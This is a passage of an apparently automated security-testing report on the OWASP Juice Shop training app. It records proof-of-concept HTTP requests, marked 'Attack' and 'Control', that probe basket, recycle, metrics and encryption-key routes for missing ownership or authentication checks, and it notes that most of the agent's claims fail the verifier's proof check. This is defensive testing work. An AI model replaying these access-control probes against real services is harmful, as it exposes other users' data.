| 11 | `POST /api/BasketItems` | account-1 | 401, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "PUT /api/BasketItems/:id updates an item by id alone, allowing another logged-in user to modify an item belonging to account-1's basket without ownership verification."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-003-c00c57f368792e53-poc.har` · [test details](#details-t-003)

<a id="t-047"></a>
#### 🟦 T-047 · Basket retrieval without ownership check — routes/basket.ts:19

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2026-12-22 22:48 UTC | [F-047](../assessment/appsec-assessment-juice-shop-standard.html#t-047) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| **4** | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| 5 | `GET /rest/user/whoami` | account-2 | 200, 121 bytes |
| **6** | `GET /rest/basket/2` | account-2 | 200, 793 bytes |
| **7** | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **8** | `GET /rest/basket/2` | anonymous | 401, 972 bytes |
| **10** | `GET /rest/basket/3` | account-2 | 200, 793 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-047-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 4** (owner reads its record) · `GET /rest/basket/1` as account-1 → 200, 1994 bytes

```http
GET /rest/basket/1 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 1
/data/UserId: 1
/data/Products/0/id: 1
/data/Products/0/BasketItem/id: 1
/data/Products/1/id: 2
/data/Products/1/BasketItem/id: 2
/data/Products/2/id: 3
```

**Normal request · step 7** (owner reads its record) · `GET /rest/basket/2` as account-1 → 200, 793 bytes

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-22T21:42:04.570Z"
```

**Normal request · step 10** (another account reads its own record) · `GET /rest/basket/3` as account-2 → 200, 793 bytes

```http
GET /rest/basket/3 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 3
/data/UserId: 3
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 5
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-22T21:42:04.570Z"
```

**Attack · step 6** (another account reads the owner's record) · `GET /rest/basket/2` as account-2 → 200, 793 bytes

```text
Compared with the normal request in step 7: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/basket/2 HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

Selected JSON fields (other content in HAR):
/data/id: 2
/data/UserId: 2
/data/Products/0/id: 4
/data/Products/0/BasketItem/id: 4
/status: "success"
/data/coupon: null
/data/createdAt: "2026-12-22T21:42:04.570Z"
```

**Control · step 8** (without login) · `GET /rest/basket/2` as anonymous → 401, 972 bytes

```http
GET /rest/basket/2 HTTP/1.1

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Visible text: UnauthorizedError: No Authorization header was found OWASP Juice Shop (Express ^4.22.1) 401 UnauthorizedError: No Authorization header was found
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/basket/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket list….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/basket/:id

the agent said: "Basket retrieval returns another user's basket without ownership check; account-2's basket should be unreadable by account-1 and unauthenticated, but readable to account-2 itself."
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
verdict not accepted: cite account-1's answered read of its own record, one whose complete answer names its user name and no other account's, or one whose identifier account-1's GET of /rest/basket lists while the other account's GET of it does not hold it; cite both
```

</details>

Cross-run key `routes/basket.ts|CWE-639` · files: `evidence/T-047-poc.har` · [test details](#details-t-047)

<a id="t-065"></a>
#### 🟦 T-065 · Encryption keys and server logs served without authentication — server.ts:301

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2026-12-22 22:52 UTC | [F-065](../assessment/appsec-assessment-juice-shop-standard.html#t-065) |

Runtime test: no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

**What the test showed:** Missing authorization not confirmed, although without a login, GET /encryptionkeys/jwt.pub returns the same answer as for account-1.

- ✓ **Access shown:** without login got the answer of step 12, identical as compared in code (step 14).
- ✓ **Control:** random path next to it, without login: 404 (step 15), so the target does not answer every path alike.
- ✓ **Rule:** The request requires a signed-in account. Source: assumed by the Verifier for finding T-065; no rule was declared for the request.

Inconclusive: the access is shown, but the verdict is not a confirmation.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /encryptionkeys/` | anonymous | 200, 7915 bytes |
| 3 | `GET /support/logs/` | anonymous | 200, 8883 bytes |
| 4 | `GET /encryptionkeys/` | anonymous | 200, 7915 bytes |
| **11** | `GET /encryptionkeys/jwt.pub` | admin-1 | 200, 248 bytes |
| **12** | `GET /encryptionkeys/jwt.pub` | account-1 | 200, 248 bytes |
| **13** | `GET /encryptionkeys/jwt.pub` | account-2 | 200, 248 bytes |
| **14** | `GET /encryptionkeys/jwt.pub` | anonymous | 200, 248 bytes |
| **15** | `GET /encryptionkeys/vrfae476f6b4287afb8` | anonymous | 404, 1074 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-065-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 12** (signed-in account) · `GET /encryptionkeys/jwt.pub` as account-1 → 200, 248 bytes

```http
GET /encryptionkeys/jwt.pub HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/x-mspublisher

[body not kept: compared in code only (VER-057), 248 bytes]
```

**Attack · step 14** (without login) · `GET /encryptionkeys/jwt.pub` as anonymous → 200, 248 bytes

```text
Compared with the normal request in step 12: same status 200, the identical answer, compared in code over the whole body, which is not kept.
```

```http
GET /encryptionkeys/jwt.pub HTTP/1.1

HTTP/1.1 200 OK
content-type: application/x-mspublisher

[binary body, 248 bytes]
```

**Step 11** · `GET /encryptionkeys/jwt.pub` as admin-1 → 200, 248 bytes

```http
GET /encryptionkeys/jwt.pub HTTP/1.1
authorization: ⟦[identity admin-1]⟧

HTTP/1.1 200 OK
content-type: application/x-mspublisher

[body not kept: compared in code only (VER-057), 248 bytes]
```

**Step 13** · `GET /encryptionkeys/jwt.pub` as account-2 → 200, 248 bytes

```http
GET /encryptionkeys/jwt.pub HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/x-mspublisher

[body not kept: compared in code only (VER-057), 248 bytes]
```

**Control · step 15** (random path next to it, without login) · `GET /encryptionkeys/vrfae476f6b4287afb8` as anonymous → 404, 1074 bytes

```http
GET /encryptionkeys/vrfae476f6b4287afb8 HTTP/1.1

HTTP/1.1 404 Not Found
content-type: text/html; charset=utf-8

[body not kept: compared in code only (VER-057), 1074 bytes]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/encryptionkeys/jwt.pub` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 8 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. Limit reached: the test agent's steps for this finding; raise them with --max-attempts.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /encryptionkeys/jwt.pub
Responses  crafted 200, 248 B · 404, 1074 B

the agent said: "The /encryptionkeys/:file route has no auth middleware, so an anonymous request should get the identical file as a privileged admin request, while a random neighboring path should not."
verdict not accepted: declare an access-control plan using an operator-supplied test resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-065-exchanges.json`, `evidence/T-065-poc.har` · [test details](#details-t-065)

<a id="t-030"></a>
#### 🟦 T-030 · Basket item update lacks owner check — routes/basketItems.ts:68

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | clear | 2026-12-22 22:54 UTC | [F-030](../assessment/appsec-assessment-juice-shop-standard.html#t-030) |

Runtime test: no result. No proof: only account-1 sent requests; the comparison with another account is missing.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/BasketItems, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/BasketItems` | account-1 | 401, 30 bytes |
| 3 | `GET /rest/basket/1` | account-1 | 200, 1994 bytes |
| 5 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |
| 6 | `GET /rest/basket/2` | account-1 | 200, 793 bytes |
| **7** | `POST /api/BasketItems` | account-1 | 200, 154 bytes |
| **8** | `GET /api/BasketItems/9` | account-1 | 200, 154 bytes |
| **11** | `GET /api/BasketItems/9` | account-1 | 200, 154 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-030-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 7** (owner creates the record) · `POST /api/BasketItems` as account-1 → 200, 154 bytes

```http
POST /api/BasketItems HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"ProductId":1,"BasketId":2,"quantity":1,"note":"vrf742fe9a9"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"id":9,"ProductId":1,"BasketId":2,"quantity":1,"updatedAt":"2026-12-22T22:53:59.835Z","createdAt":"2026-12-22T22:53:59.835Z"}}
```

**Normal request · step 8** (owner reads its record) · `GET /api/BasketItems/9` as account-1 → 200, 154 bytes

```http
GET /api/BasketItems/9 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"ProductId":1,"BasketId":2,"id":9,"quantity":1,"createdAt":"2026-12-22T22:53:59.835Z","updatedAt":"2026-12-22T22:53:59.835Z"}}
```

**Normal request · step 11** (owner reads its record) · `GET /api/BasketItems/9` as account-1 → 200, 154 bytes

```http
GET /api/BasketItems/9 HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":{"ProductId":1,"BasketId":2,"id":9,"quantity":1,"createdAt":"2026-12-22T22:53:59.835Z","updatedAt":"2026-12-22T22:53:59.835Z"}}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/BasketItems/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 7 HTTP responses. Request entries without a recorded response: 3.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. No proof: only account-1 sent requests; the comparison with another account is missing.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/BasketItems/:id

the agent said: "A normal user can PUT another user's basket item by id, since the lookup has no ownership filter."
```

</details>

Cross-run key `routes/basketitems.ts|CWE-639` · files: `evidence/T-030-poc.har` · [test details](#details-t-030)

<a id="t-106"></a>
#### 🟦 T-106 · Unauthenticated Prometheus metrics endpoint — server.ts:769

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-306 · access control | clear | 2026-12-22 23:05 UTC | [F-106](../assessment/appsec-assessment-juice-shop-standard.html#t-106) |

Runtime test: no result. Agent's assessment: Variant-001 requires browser-navigation capability, which is marked unavailable for this run.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Variant-001 requires browser-navigation capability, which is marked unavailable for this run.

Cross-run key `server.ts|CWE-306` · [test details](#details-t-106)

<a id="t-108"></a>
#### 🟦 T-108 · Directory listing of encryption keys and server logs — server.ts:300

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-548 · access control | clear | 2026-12-22 23:06 UTC | [F-108](../assessment/appsec-assessment-juice-shop-standard.html#t-108) |

Runtime test: no result. Agent's assessment: Variant v1 requires browser-navigation capability which is unavailable in this run; plan_test was refused twice on this ground, and direct http_request to the finding's route is refused for this proof method (cross-identity-contrast requir….

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Variant v1 requires browser-navigation capability which is unavailable in this run; plan_test was refused twice on this ground, and direct http_request to the finding's route is refused for this proof method (cross-iden….

Cross-run key `server.ts|CWE-548` · [test details](#details-t-108)

<a id="t-112"></a>
#### 🟦 T-112 · Recycle records readable by id without authentication — server.ts:418

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | needs-attention | 2026-12-22 23:09 UTC | [F-112](../assessment/appsec-assessment-juice-shop-standard.html#t-112) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/Recycles, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `POST /api/Recycles` | account-1 | 201, 182 bytes |
| **3** | `GET /api/Recycles/10` | account-1 | 200, 184 bytes |
| **4** | `GET /api/Recycles/10` | anonymous | 200, 184 bytes |
| **5** | `GET /api/Recycles/10` | account-2 | 200, 184 bytes |
| 10 | `POST /api/Recycles` | account-1 | 201, 182 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-112-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 2, which is not an exact quote from its recorded answer; the excerpt of step 3, which is not an exact quote from its recorded answer; the excerpt of step 4, which is not an exact quote from its recorded answer; the excerpt of step 5, which is not an exact quote from its recorded answer; mark 1, which is not in the answer shown of step 4; mark 2, which is not in the answer shown of step 5.

```text
Test agent's account: An attacker without any login, or logged in as a different account, can fetch another user's recycle record (UserId, AddressId) just by guessing/incrementing the numeric id in GET /api/Recycles/:id.
```

**Normal request · step 2** · `POST /api/Recycles` as account-1 → 201, 182 bytes

```text
Test agent: Owner (account-1) creates a recycle record
```

```http
POST /api/Recycles HTTP/1.1

{"UserId":1,"AddressId":1,"quantity":1,"RecycleLocation":"vrf8c3611cdfd96fd7e"}

HTTP/1.1 201 Created
location: /api/Recycles/10
content-type: application/json; charset=utf-8
```

**Normal request · step 3** · `GET /api/Recycles/10` as account-1 → 200, 184 bytes

```text
Test agent: Owner reads back the record
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 4** · `GET /api/Recycles/10` as anonymous → 200, 184 bytes

```text
Test agent: Unauthenticated request to the same record id
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 5** · `GET /api/Recycles/10` as account-2 → 200, 184 bytes

```text
Test agent: Different account (account-2) requests the same record id
```

```http
GET /api/Recycles/10 HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Recycles/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 5 HTTP responses.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Recycles/:id

the agent said: "GET /api/Recycles/:id returns a record's UserId/AddressId to unauthenticated callers and other accounts, not just the owner."
verdict not accepted: the owner's read does not show the marker
verdict not accepted: the owner's read does not show the marker
```

</details>

Cross-run key `server.ts|CWE-639` · files: `evidence/T-112-poc.har` · [test details](#details-t-112)

<a id="t-123"></a>
#### 🟦 T-123 · Order tracking lacks owner binding — routes/trackOrder.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-639 · access control | clear | 2026-12-22 23:12 UTC | [F-123](../assessment/appsec-assessment-juice-shop-standard.html#t-123) |

Runtime test: no result. Agent's assessment: The existing-record proof requires at least one order belonging to each of the two normal accounts, discoverable via /rest/order-history.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /rest/order-history` | account-1 | 200, 30 bytes |
| **3** | `GET /rest/order-history` | account-2 | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-123-1276ee14081325d1-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 2** (owner reads its record) · `GET /rest/order-history` as account-1 → 200, 30 bytes

```http
GET /rest/order-history HTTP/1.1
authorization: ⟦[identity account-1]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 3** (another account reads the owner's record) · `GET /rest/order-history` as account-2 → 200, 30 bytes

```text
Compared with the normal request in step 2: same status 200, the identical answer, compared in code over the whole body.
```

```http
GET /rest/order-history HTTP/1.1
authorization: ⟦[identity account-2]⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/rest/track-order/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The existing-record proof requires at least one order belonging to each of the two normal accounts, discoverable via /rest/order-history.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/track-order/:id

the agent said: "Order tracking route returns order data for any caller regardless of ownership, since it queries by orderId alone."
```

</details>

Cross-run key `routes/trackorder.ts|CWE-639` · files: `evidence/T-123-1276ee14081325d1-poc.har` · [test details](#details-t-123)

<a id="t-131"></a>
#### 🟦 T-131 · Metrics endpoint served without authentication — server.ts:714

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | clear | 2026-12-22 23:15 UTC | [F-131](../assessment/appsec-assessment-juice-shop-standard.html#t-131) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without creden.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **2** | `GET /metrics` | admin-1 | 200, 26385 bytes |
| **3** | `GET /metrics` | account-1 | 200, 26395 bytes |
| **4** | `GET /metrics` | account-2 | 200, 26396 bytes |
| **5** | `GET /metrics` | anonymous | 200, 26396 bytes |
| 6 | `GET /vrfbfc68b0eb23756ef` | anonymous | 200, 9984 bytes |
| **12** | `GET /metrics` | admin-1 | 200, 26403 bytes |
| **13** | `GET /metrics` | account-1 | 200, 26413 bytes |
| **14** | `GET /metrics` | account-2 | 200, 26410 bytes |
| **15** | `GET /metrics` | anonymous | 200, 26419 bytes |
| 16 | `GET /vrfbfc68b0e6451337f` | anonymous | 200, 9984 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-131-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 5, which is not an exact quote from its recorded answer; the excerpt of step 15, which is not an exact quote from its recorded answer.

```text
Test agent's account: All four identities (admin-1, account-1, account-2, anonymous) receive HTTP 200 OK from GET /metrics with the same Prometheus metrics structure and content-type, suggesting no authentication gate on the route. However the proof mechanism withholds response bodies for the role-based requests and the metrics payload includes live counters that increment between requests, so an exact-match compariso…
```

**Normal request · step 2** · `GET /metrics` as admin-1 → 200, 26385 bytes

```text
Test agent: GET /metrics as admin-1 (privileged account)
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 3** · `GET /metrics` as account-1 → 200, 26395 bytes

```text
Test agent: GET /metrics as account-1 (normal account)
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 4** · `GET /metrics` as account-2 → 200, 26396 bytes

```text
Test agent: GET /metrics as account-2 (normal account)
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 5** · `GET /metrics` as anonymous → 200, 26396 bytes

```text
Test agent: GET /metrics without credentials
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8
```

**Normal request · step 12** · `GET /metrics` as admin-1 → 200, 26403 bytes

```text
Test agent: Second GET /metrics as admin-1
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 13** · `GET /metrics` as account-1 → 200, 26413 bytes

```text
Test agent: Second GET /metrics as account-1
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Normal request · step 14** · `GET /metrics` as account-2 → 200, 26410 bytes

```text
Test agent: Second GET /metrics as account-2
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK

[body not kept: compared in code only (VER-057)]
```

**Control · step 15** · `GET /metrics` as anonymous → 200, 26419 bytes

```text
Test agent: Second GET /metrics without credentials
```

```http
GET /metrics HTTP/1.1

HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/metrics` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 10 HTTP responses. Request entries without a recorded response: 1.
- **Result** — without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is n….

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /metrics
Responses  crafted 200, 26385 B · 200, 26395 B · 200, 26396 B · 200, 9984 B · 200, 26403 B · 200, 26413 B · 200, 26410 B · 200, 26419 B

the agent said: "The /metrics endpoint has no auth guard, so an anonymous request returns the same metrics data an authenticated account would see."

experiment check: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
verdict not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
verdict not accepted: without credentials: the request without credentials did not receive the identical answer admin-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it; with the privileged account: a request without a role got a 2xx answer, so the privileged-function comparison cannot confirm this finding; missing authentication is proven by the comparison without credentials (signed_in) or a configured test_resource
```

</details>

Cross-run key `server.ts|CWE-862` · files: `evidence/T-131-poc.har` · [test details](#details-t-131)

<a id="t-084"></a>
#### 🟦 T-084 · Unauthenticated write access to generated Products and Hints — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-306 · access control | clear | 2026-12-22 23:19 UTC | [F-084](../assessment/appsec-assessment-juice-shop-standard.html#t-084) |

Runtime test: no result. Agent's assessment: The finding requires a cross-identity-contrast access-control proof for an unauthenticated PUT to /api/Products/:id.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The finding requires a cross-identity-contrast access-control proof for an unauthenticated PUT to /api/Products/:id.

Cross-run key `server.ts|CWE-306` · [test details](#details-t-084)

<a id="t-088"></a>
#### 🟦 T-088 · Hint update route unguarded — server.ts:538

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟡 Medium, unchanged | CWE-862 · access control | not-reviewed | 2026-12-22 23:20 UTC | [F-088](../assessment/appsec-assessment-juice-shop-standard.html#t-088) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`
- **Deviation:** the owner created its own test resource with POST /api/Hints, a route the assessment names for this resource outside this finding (VER-043).

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /api/Hints` | account-1 | 401, 994 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request in `/api/Hints/:id` may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/Hints/:id

